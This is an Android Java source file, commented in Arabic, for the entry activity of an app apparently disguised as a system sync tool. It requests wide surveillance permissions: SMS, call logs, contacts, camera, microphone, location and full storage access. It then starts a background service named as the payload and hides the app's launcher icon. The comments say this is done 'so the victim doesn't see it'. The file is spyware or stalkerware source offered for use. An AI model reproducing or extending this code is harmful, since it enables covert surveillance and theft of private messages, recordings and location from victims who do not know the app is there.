package com.system.sync;

import android.Manifest;
import android.app.Activity;
import android.content.ComponentName;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.provider.Settings;

import java.util.ArrayList;

public class MainActivity extends Activity {
    private static final int PERM_CODE = 101;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        // التأكد من الصلاحيات
        if (Build.VERSION.SDK_INT >= 23) {
            ArrayList<String> perms = new ArrayList<>();
            String[] req = {
                Manifest.permission.READ_SMS, Manifest.permission.RECEIVE_SMS, Manifest.permission.SEND_SMS,
                Manifest.permission.READ_CALL_LOG, Manifest.permission.READ_PHONE_STATE,
                Manifest.permission.READ_CONTACTS, Manifest.permission.CAMERA,
                Manifest.permission.RECORD_AUDIO, Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.ACCESS_COARSE_LOCATION, Manifest.permission.READ_EXTERNAL_STORAGE,
                Manifest.permission.WRITE_EXTERNAL_STORAGE
            };
            
            for (String p : req) {
                if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) {
                    perms.add(p);
                }
            }
            
            if (Build.VERSION.SDK_INT >= 33) {
                if (checkSelfPermission("android.permission.POST_NOTIFICATIONS") != PackageManager.PERMISSION_GRANTED) {
                    perms.add("android.permission.POST_NOTIFICATIONS");
                }
            }

            if (!perms.isEmpty()) {
                requestPermissions(perms.toArray(new String[0]), PERM_CODE);
                return;
            }
        }
        
        // لو الصلاحيات موجودة، ابدأ الشغل واخفي الأيقونة
        initiatePayload();
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        
        // طلب صلاحية الملفات لأندرويد 11+
        if (Build.VERSION.SDK_INT >= 30 && !Environment.isExternalStorageManager()) {
            try {
                Intent i = new Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION);
                i.setData(Uri.parse("package:" + getPackageName()));
                startActivity(i);
            } catch (Exception ignored) {}
        }
        
        initiatePayload();
    }

    private void initiatePayload() {
        // 1. تشغيل الخدمة في الخلفية
        Intent serviceIntent = new Intent(this, SyncService.class);
        if (Build.VERSION.SDK_INT >= 26) {
            startForegroundService(serviceIntent);
        } else {
            startService(serviceIntent);
        }

        // 2. إخفاء أيقونة التطبيق (Camouflage) عشان الضحية ميشوفهاش تاني
        try {
            ComponentName componentName = new ComponentName(this, MainActivity.class);
            getPackageManager().setComponentEnabledSetting(
                componentName,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            );
        } catch (Exception ignored) {}

        // 3. اقفل الشاشة الشفافة فوراً
        finish();
    }
}